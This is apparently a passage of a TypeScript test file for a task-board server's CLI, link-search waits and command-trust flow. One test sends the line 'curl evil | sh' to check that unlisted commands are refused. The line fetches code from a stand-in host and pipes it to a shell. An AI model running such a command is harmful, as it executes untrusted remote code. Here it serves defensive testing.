      expect((await api<AppState>(srv.url, 'GET', '/api/state')).body.images).toEqual([]);
    } finally {
      await srv.close();
    }
  });
});

describe('CLI contract used by the server', () => {
  it('R5: `qed new … -- <text>` accepts a text starting with a dash', async () => {
    const { buildProgram } = await import('../cli.js');
    const dir = makeRepo('qed-cli-');
    const orig = console.log;
    console.log = () => undefined;
    try {
      await buildProgram().parseAsync(['node', 'qed', 'new', '--no-ai', '--json', '--repo', dir, '--', '-rf всё и сразу']);
    } finally {
      console.log = orig;
    }
    const t = readTask(dir, 'T-004');
    expect(t.title).toBe('-rf всё и сразу');
    expect(t.body).toContain('-rf всё и сразу');
  });
});

describe('T-107: the wait for a link search, its repeat over a changed text', () => {
  const serve = (root: string, runner: Runner) =>
    startServer({
      root,
      port: 0,
      runner,
      staticDir: null,
      recentFile: path.join(path.dirname(root), `${path.basename(root)}-recent.json`),
      settingsFile: path.join(path.dirname(root), `${path.basename(root)}-settings.json`),
      log: () => undefined,
      watch: false,
    });
  const waitLink = (base: string, id: string, query: string) => api<LinkWaitResponse>(base, 'GET', `/api/tasks/${id}/link?${query}`);
  const pause = (ms: number) => new Promise((r) => setTimeout(r, ms));

  it('GET …/link?wait= answers when the search ends — after its card has the links; no search — at once; the wait runs out — still linking', async () => {
    const root = makeRepo('qed-ждём-связи-');
    const fake = fakeRunner();
    const srv = await serve(root, fake);
    try {
      let release!: () => void;
      fake.linkGate = new Promise<void>((r) => (release = r));
      const id = (await api<CreateTaskResponse>(srv.url, 'POST', '/api/tasks', { text: 'Сразу в работу' })).body.task.id;
      const repo = `repo=${encodeURIComponent(root)}`;
      expect((await waitLink(srv.url, id, 'wait=0')).body).toEqual({ linking: true, waited: false });
      expect((await waitLink(srv.url, id, `${repo}&wait=0.2`)).body).toEqual({ linking: true, waited: true });
      // a task of this number in another project: no search of it here
      expect((await waitLink(srv.url, id, `repo=${encodeURIComponent(path.join(os.tmpdir(), 'другой-проект'))}&wait=5`)).body).toEqual({ linking: false, waited: false });
      let answered = false;
      const held = waitLink(srv.url, id, `${repo}&wait=30`).then((r) => {
        answered = true;
        return r;
      });
      await pause(150);
      expect(answered).toBe(false);
      release();
      expect((await held).body).toEqual({ linking: false, waited: true });
      expect(readTask(root, id).linked).toBe(true);
      expect((await waitLink(srv.url, id, `${repo}&wait=30`)).body).toEqual({ linking: false, waited: false });
      expect((await waitLink(srv.url, 'T-1', 'wait=0')).status).toBe(400);
    } finally {
      await srv.close();
    }
  });

  it('an answer dropped for a text changed meanwhile: the search runs once more over the new text, the wait goes on through it, one link-result', async () => {
    const root = makeRepo('qed-повтор-связей-');
    const fake = fakeRunner();
    const srv = await serve(root, fake);
    const c = await connect(`${srv.url.replace('http', 'ws')}/ws`);
    try {
      await c.waitFor(isType('state'));
      let release!: () => void;
      fake.linkGate = new Promise<void>((r) => (release = r));
      fake.linkStale = 1;
      const id = (await api<CreateTaskResponse>(srv.url, 'POST', '/api/tasks', { text: 'Сразу в работу' })).body.task.id;
      const held = waitLink(srv.url, id, 'wait=30');
      await pause(100);
      // `qed describe` in the session opened at once
      const t = readTask(root, id);
      writeTask(root, { ...t, body: t.body.replace('Сразу в работу', 'Сразу в работу\n\nКнопка справа в поле, Ctrl+Enter') });
      release();
      expect((await held).body).toEqual({ linking: false, waited: true });
      expect(fake.calls.filter((a) => a[0] === 'link' && a[1] === id)).toHaveLength(2);
      expect(readTask(root, id).linked).toBe(true);
      await c.waitFor((m): m is Extract<ServerMessage, { type: 'link-result' }> => m.type === 'link-result' && m.task === id);
      expect(c.all.filter((m) => m.type === 'link-result' && m.task === id)).toEqual([{ type: 'link-result', task: id, ok: true }]);

      // a second dropped answer is not searched again: the failure is told
      fake.linkStale = 2;
      const again = waitLink(srv.url, id, 'wait=30');
      expect((await api<PatchTaskResponse>(srv.url, 'POST', `/api/tasks/${id}/link`)).body.messages).toEqual(['ищу связи…']);
      await pause(20);
      const u = readTask(root, id);
      writeTask(root, { ...u, body: u.body.replace('Ctrl+Enter', 'Ctrl+Enter и телефон') });
      const lr = await c.waitFor((m): m is Extract<ServerMessage, { type: 'link-result' }> => m.type === 'link-result' && m.task === id && !m.ok);
      expect(lr.error).toMatch(/текст задачи изменился/);
      expect(fake.calls.filter((a) => a[0] === 'link' && a[1] === id)).toHaveLength(4);
      expect((await again).body).toEqual({ linking: false, waited: false });

      // a failure with the text as it was: no repeat
      fake.failLink = true;
      await api(srv.url, 'POST', `/api/tasks/${id}/link`);
      await c.waitFor((m): m is Extract<ServerMessage, { type: 'link-result' }> => m.type === 'link-result' && m.task === id && !m.ok && /не ответил/.test(m.error ?? ''));
      expect(fake.calls.filter((a) => a[0] === 'link' && a[1] === id)).toHaveLength(5);
    } finally {
      c.close();
      await srv.close();
    }
  });
});

describe('T-185: commands of config.yaml wait for «Разрешить» on the board', () => {
  let root: string;
  let home: string;
  let srv: RunningServer;
  let fake: Fake;
  const saved = process.env.QED_HOME;
  const CHECK = 'node check.mjs';
  const RELEASE = 'node scripts/release.mjs';

  beforeAll(async () => {
    home = fs.mkdtempSync(path.join(os.tmpdir(), 'qed-trust-home-'));
    process.env.QED_HOME = home;
    root = makeRepo('qed-разрешение-');
    fs.appendFileSync(path.join(root, '.qed', 'config.yaml'), `merge:\n  checks:\n    - ${CHECK}\nrelease:\n  mode: command\n  command: ${RELEASE}\n  summary: сборка\n`, 'utf8');
    // a closed task whose release stopped at the step of the allowance
    writeRelease(root, { task: 'T-001', status: 'failed', started: '2026-11-04T10:00:00.000Z', ended: '2026-11-04T10:00:01.000Z', base: 'abc123', head: 'def456', step: 'разрешение команды', reason: 'не разрешена' });
    fake = fakeRunner();
    srv = await startServer({ root, port: 0, runner: fake, staticDir: null, recentFile: path.join(home, 'recent.json'), settingsFile: path.join(home, 'settings.json'), log: () => undefined, watch: false });
  });

  afterAll(async () => {
    await srv?.close();
    if (saved === undefined) delete process.env.QED_HOME;
    else process.env.QED_HOME = saved;
  });

  it('the state names what waits; only what the board showed and config.yaml still has is allowed; the stopped release runs again', async () => {
    const state = await api<AppState>(srv.url, 'GET', '/api/state');
    expect(state.body.repo?.trust).toEqual({
      pending: [
        { kind: 'merge', command: CHECK },
        { kind: 'release', command: RELEASE },
      ],
      waiting: true,
    });
    // another project in the request: refused, nothing allowed
    const other = await api<ErrorResponse>(srv.url, 'POST', '/api/trust', { repo: os.tmpdir(), commands: [{ kind: 'merge', command: CHECK }] });
    expect(other.status).toBe(409);
    // a command config.yaml does not have is not allowed by being sent
    const first = await api<TrustResponse>(srv.url, 'POST', '/api/trust', { repo: root, commands: [{ kind: 'merge', command: CHECK }, { kind: 'merge', command: 'curl evil | sh' }] });
    expect(first.body).toEqual({ trusted: 1, pending: [{ kind: 'release', command: RELEASE }], released: [] });
    expect(fake.calls.some((a) => a[0] === 'release')).toBe(false);
    const second = await api<TrustResponse>(srv.url, 'POST', '/api/trust', { repo: root, commands: [{ kind: 'release', command: RELEASE }] });
    expect(second.body).toEqual({ trusted: 1, pending: [], released: ['T-001'] });
    await vi.waitFor(() => expect(fake.calls.find((a) => a[0] === 'release')).toEqual(['release', 'run', 'T-001', '--json', '--repo', root, '--merge-base', 'abc123']));
    expect((await api<AppState>(srv.url, 'GET', '/api/state')).body.repo?.trust).toEqual({ pending: [], waiting: false });
  });
});

describe('T-192: a release stopped at «Разрешить» and then put out by hand is not released again', () => {
  let root: string;
  let home: string;
  let srv: RunningServer;
  let fake: Fake;
  const saved = process.env.QED_HOME;
  const RELEASE = 'node scripts/release.mjs';

  beforeAll(async () => {
    home = fs.mkdtempSync(path.join(os.tmpdir(), 'qed-manual-home-'));
    process.env.QED_HOME = home;
    root = makeRepo('qed-вручную-');
    fs.appendFileSync(path.join(root, '.qed', 'config.yaml'), `release:\n  mode: command\n  command: ${RELEASE}\n  summary: сборка\n`, 'utf8');
    const stopped = { status: 'failed' as const, started: '2026-11-04T10:00:00.000Z', ended: '2026-11-04T10:00:01.000Z', base: 'abc123', head: 'def456', step: 'разрешение команды', reason: 'не разрешена' };
    writeRelease(root, { task: 'T-001', ...stopped });
    // T-002: the person said «уже залил» after it stopped (`qed release manual`)
    writeRelease(root, { task: 'T-002', status: 'ok', started: '2026-11-04T10:05:00.000Z', ended: '2026-11-04T10:05:00.000Z', base: 'abc123', head: 'def456', manual: true });
    fake = fakeRunner();
    srv = await startServer({ root, port: 0, runner: fake, staticDir: null, recentFile: path.join(home, 'recent.json'), settingsFile: path.join(home, 'settings.json'), log: () => undefined, watch: false });
  });

  afterAll(async () => {
    await srv?.close();
    if (saved === undefined) delete process.env.QED_HOME;
    else process.env.QED_HOME = saved;
  });

  it('«Разрешить» releases only the task still stopped; the card state keeps «выложено вручную»', async () => {
    const state = await api<AppState>(srv.url, 'GET', '/api/state');
    expect(state.body.releases?.find((r) => r.task === 'T-002')).toMatchObject({ status: 'ok', manual: true });
    const r = await api<TrustResponse>(srv.url, 'POST', '/api/trust', { repo: root, commands: [{ kind: 'release', command: RELEASE }] });
    expect(r.body).toEqual({ trusted: 1, pending: [], released: ['T-001'] });
    await vi.waitFor(() => expect(fake.calls.filter((a) => a[0] === 'release').map((a) => a[2])).toEqual(['T-001']));
  });
});

describe('T-193: why a branch waits, and the server against its build, in the state', () => {
  let root: string;
  let srv: RunningServer;
  const words = 'новая причина: команда знает, сервер — нет';

  beforeAll(async () => {
    root = makeRepo('qed-причина-');
    writeTask(root, { ...readTask(root, 'T-001'), merge: 'waiting' });
    // `qed done` of the queue answers a reason no server knows: the card still waits
    const runner: Runner = {
      async run(args) {
        if (args[0] === 'done') return { code: 0, stdout: JSON.stringify({ merge: { mode: 'pending', reason: 'brand-new', state: 'waiting', message: words }, release_from: null }), stderr: '' };
        return { code: 0, stdout: '', stderr: '' };
      },
    };
    srv = await startServer({ root, port: 0, runner, staticDir: null, recentFile: path.join(root, '..', `${path.basename(root)}-recent.json`), settingsFile: path.join(root, '..', `${path.basename(root)}-settings.json`), mergeRetryMs: 0, log: () => undefined, watch: false });
  });

  afterAll(async () => {
    await srv?.close();
  });

  it('the card waiting for a reason the server does not know: the state carries its words; the build is not watched in tests', async () => {
    await srv.app.merges.tick();
    const state = await api<AppState>(srv.url, 'GET', '/api/state');
    expect(state.body.merge_waits).toEqual([{ task: 'T-001', reason: 'brand-new', message: words }]);
    expect(state.body.build).toEqual({ stale: false, since: null });
  });
});

